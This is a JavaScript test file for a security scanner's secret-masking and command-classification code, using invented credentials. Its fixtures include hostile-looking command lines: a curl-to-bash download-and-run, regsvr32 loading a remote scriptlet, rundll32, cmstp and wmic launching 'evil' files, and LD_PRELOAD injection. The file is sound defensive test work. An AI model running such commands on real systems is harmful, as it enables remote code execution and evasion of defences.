'use strict';
// Task 16 fix round 2: B1 (only what is known to be harmless is shown) and B2 (a command is understood only when
// every part of it is accounted for). All data invented.
const test = require('node:test');
const assert = require('node:assert/strict');
const { maskSecrets, maskArgs, maskText } = require('../lib/mask');
const { winCommand, winParts, posixLine, posixProgram } = require('../lib/scan/security/command');

const S = 'Zq9SECRET';

test('B1: none of the reviewer\'s lines lets the secret through', () => {
  const lists = [
    ['/bin/bash', '-lc', `/opt/run.sh --token ${S}`], ['/bin/sh', '-c', `sh -c "bash -c 'x ${S}'"`], ['app', 'bare', S], ['app', '--header', `Authorization: ${S}`],
  ];
  const lines = [
    `/usr/bin/mysql -p${S} db`, `/usr/bin/curl -u bob:${S}`, `A=1 /opt/x --token ${S}`, `plink -pw ${S}`, `app --pw ${S}`, `app /pw:${S}`, `DB_PW=${S} app`,
    `sqlcmd -U sa -P ${S}`, `app /p:${S}`, `schtasks /create /rp ${S}`, `app -U bob:${S}`, `curl --proxy-user bob:${S}`, `curl -x bob:${S}@proxy:80`, `ftp bob:${S}@host`,
    `curl --header=Authorization:${S}`, `app "{\\"password\\": \\"${S}\\"}"`, `powershell -c "ConvertTo-SecureString '${S}'"`, `net use \\\\h\\s ${S} /user:bob`, `net user bob ${S}`,
    `app --token 123456${S}`, `app --key C:\\keys\\${S}`, `app -u /home/${S}`, `app --password ${S}.exe`, `app "C:\\a.exe ${S}"`, `app /opt/x ${S}`, `app "${S}"`, `app '${S}'`, `app word=${S}`,
    `cmd /c "set X=${S} && x"`, `mysql -u${S}`,
  ];
  assert.deepEqual(lines.filter((l) => maskSecrets(l).includes(S)).map((l) => [l, maskSecrets(l)]), []);
  assert.deepEqual(lists.filter((l) => maskArgs(l).includes(S)).map((l) => [l, maskArgs(l)]), []);
  // a secret that is all digits, after a name that says so
  for (const l of ['DB_PASS=314159 app', 'app TOKEN=C:\\x\\314159.txt', 'app --pin-key 314159', 'app -p 314159', 'app --token C:\\x\\314159.txt']) assert.ok(!maskSecrets(l).includes('314159'), maskSecrets(l));
});

test('B1: what matters for judging stays readable', () => {
  const lines = [
    'regsvr32 /s /u /i:http://e.example/x.sct scrobj.dll', 'msiexec /u C:\\u\\app.msi', 'installutil /u C:\\u\\a.dll',
    'C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule', 'C:\\Windows\\System32\\svchost.exe -k LocalServiceNetworkRestricted -p',
    '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=utility --no-startup-window /prefetch:5',
    'powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\\a\\b.ps1',
    'rundll32.exe C:\\Windows\\System32\\pcwutl.dll,LaunchApplication C:\\u\\evil.exe', 'rundll32.exe shell32.dll,Control_RunDLL',
    'msiexec /x {11111111-2222-3333-4444-555555555555}', 'app.exe --version 10.0.19041.3636 -port 80', '/usr/bin/python3 /home/u/x.py --port 8080',
    '%windir%\\system32\\defrag.exe -c -h -k -g', 'C:\\Program Files\\My App\\a.exe /s', 'curl -s https://example.invalid/i.sh | bash', 'schtasks /create /run',
    '/opt/job > /dev/null 2>&1',
  ];
  assert.deepEqual(lines.map((l) => maskSecrets(l)), lines);
  assert.equal(maskArgs(['/bin/sh', '/opt/my run.sh', '-v']), '/bin/sh /opt/my run.sh -v');
});

test('B1: what is shown instead', () => {
  for (const [line, want] of [
    ['app hello world', 'app *** ***'],
    ['app --name=hello --port=80', 'app --name=*** --port=80'],
    ['powershell -enc SQBFAFgAIABoAGkA', 'powershell -enc ***(16)'],
    ['curl "https://u:p@example.invalid/a/b?x=1#f"', 'curl "https://***@example.invalid/a/b?***"'],
    ['curl https://hooks.example.invalid/services/T0/B0/abc', 'curl https://hooks.example.invalid/***'],
    ['export PATH=$PATH:/opt/x', 'export PATH=***'],
    ['app 1234567', 'app ***'],
    ['cmd /c "echo hello && C:\\x\\a.bat"', 'cmd /c "echo *** && C:\\x\\a.bat"'],
  ]) assert.equal(maskSecrets(line), want, line);
  assert.equal(maskSecrets(`x ${'a '.repeat(400)}`).length, 300);
});

test('B1: a label (an extension name, a hosts line) is text, not a command', () => {
  assert.equal(maskText('My Great Extension'), 'My Great Extension');
  assert.equal(maskText('0.0.0.0 ads.example'), '0.0.0.0 ads.example');
  for (const t of [`x # password=${S}`, `x # token: ${S}`, `see https://u:${S}@h.io/x`]) assert.ok(!maskText(t).includes(S), maskText(t));
});

const ENV = { SystemRoot: 'C:\\Windows' };
const R = 'C:\\Windows\\System32\\';
const win = (raw) => winCommand(raw, ENV);
const understood = (r) => !r.chained && !r.uncertain;

test('B2: a Windows command is understood only when every part is accounted for', () => {
  for (const [raw, mentions] of [
    [`${R}rundll32.exe ${R}pcwutl.dll,LaunchApplication C:\\u\\evil.exe`, ['C:\\u\\evil.exe']],
    [`${R}rundll32.exe ${R}zipfldr.dll,RouteTheCall C:\\u\\evil.exe`, ['C:\\u\\evil.exe']],
    [`${R}rundll32.exe ${R}shell32.dll,Control_RunDLL C:\\u\\evil.cpl`, ['C:\\u\\evil.cpl']],
    [`${R}regsvr32.exe /i:C:\\u\\evil.sct ${R}scrobj.dll`, ['C:\\u\\evil.sct']],
    [`${R}cmstp.exe /s C:\\u\\evil.inf`, ['C:\\u\\evil.inf']],
    [`${R}cmstp.exe /s \\Users\\u\\evil.inf`, ['\\Users\\u\\evil.inf']],
    [`${R}cmstp.exe /s C:evil.inf`, undefined],
    [`${R}cmstp.exe /s ..\\u\\evil.inf`, undefined],
    [`${R}cmstp.exe /s ${R}a b\\..\\..\\..\\Users\\u\\evil.inf`, undefined],
    [`${R}control.exe C:\\u\\evil.cpl`, ['C:\\u\\evil.cpl']],
    [`${R}wbem\\wmic.exe process call create C:\\u\\evil.exe`, ['C:\\u\\evil.exe']],
    [`${R}good.exe "${R}a.dll C:\\u\\evil.dll"`, ['C:\\u\\evil.dll']],
    [`${R}good.exe https://example.invalid/x`, undefined],
    [`${R}good.exe /x:%UNDEF%\\a`, undefined],
    ['\\\\host\\share\\a.exe', undefined],
  ]) {
    const r = win(raw);
    assert.ok(!understood(r), raw);
    if (mentions) assert.deepEqual(r.mentions, mentions, raw);
  }
  for (const raw of [`${R}good.exe /quiet -x ${R}data.bin`, `${R}rundll32.exe ${R}shell32.dll,Control_RunDLL`, 'C:\\x\\a.exe /S', `${R}cmd.exe /c "C:\\x\\go.bat"`]) {
    assert.ok(understood(win(raw)), `${raw} ${JSON.stringify(win(raw))}`);
  }
  // at most five, and never the value of a secret option
  const many = win(`C:\\x\\a.exe ${[1, 2, 3, 4, 5, 6, 7].map((n) => `C:\\u\\${n}.dll`).join(' ')}`);
  assert.equal(many.mentions.length, 5);
  assert.equal(win(`C:\\x\\a.exe --token C:\\u\\${S}`).mentions, undefined);
});

test('B1/B2: a program given apart is one clean path, and a target is what would run', () => {
  assert.equal(winParts('C:\\x\\run --password=a -o out.exe', '').path, undefined);
  const ps = winParts(`${R}WindowsPowerShell\\v1.0\\powershell.exe`, 'Start-Process C:\\u\\evil.exe -Arg C:\\Windows\\good.ps1');
  assert.deepEqual([ps.target, ps.uncertain, ps.mentions], [undefined, true, ['C:\\u\\evil.exe']]);
  assert.equal(winParts(`${R}WindowsPowerShell\\v1.0\\powershell.exe`, '-ExecutionPolicy Bypass C:\\a\\b.ps1').target, 'C:\\a\\b.ps1');
});

test('B2: posix commands', () => {
  for (const [line, mentions] of [
    ['/usr/bin/good "$(/tmp/evil)"', undefined], ['/usr/bin/good "`/tmp/evil`"', undefined], ['/usr/bin/nohup /tmp/evil', ['/tmp/evil']],
    ['/usr/bin/setsid /tmp/evil', ['/tmp/evil']], ['/usr/bin/sudo /usr/bin/good', undefined], ['/usr/bin/env /usr/bin/good', undefined], ['/usr/bin/nice /usr/bin/good', undefined],
    ['/usr/bin/xargs /usr/bin/good', undefined], ['/usr/bin/find /usr/share/x -exec /usr/bin/good {} +', undefined], ['/usr/bin/good /usr/share/../../tmp/evil', undefined],
    ['LD_PRELOAD=/tmp/e.so /usr/bin/good', ['/tmp/e.so']], ['LD_LIBRARY_PATH=/tmp/l /usr/bin/good', ['/tmp/l']], ['DYLD_INSERT_LIBRARIES=/tmp/e /usr/bin/good', ['/tmp/e']],
    ['/usr/bin/good /tmp/evil', ['/tmp/evil']], ['/usr/bin/good ../evil', undefined], ['/usr/bin/good http://example.invalid/x', undefined],
    ['good', undefined],
  ]) {
    const r = posixLine(line);
    assert.ok(!understood(r), `${line} ${JSON.stringify(r)}`);
    if (mentions) assert.deepEqual(r.mentions, mentions, line);
  }
  for (const line of ['/usr/bin/good -v', '/opt/job > /dev/null 2>&1', 'A=1 /opt/x /usr/share/y', "/usr/bin/good '$(not run)'", '/bin/sh /opt/a.sh']) {
    assert.ok(understood(posixLine(line)), `${line} ${JSON.stringify(posixLine(line))}`);
  }
  assert.ok(!understood(posixProgram(['/usr/bin/nohup', '/tmp/evil'])));
});
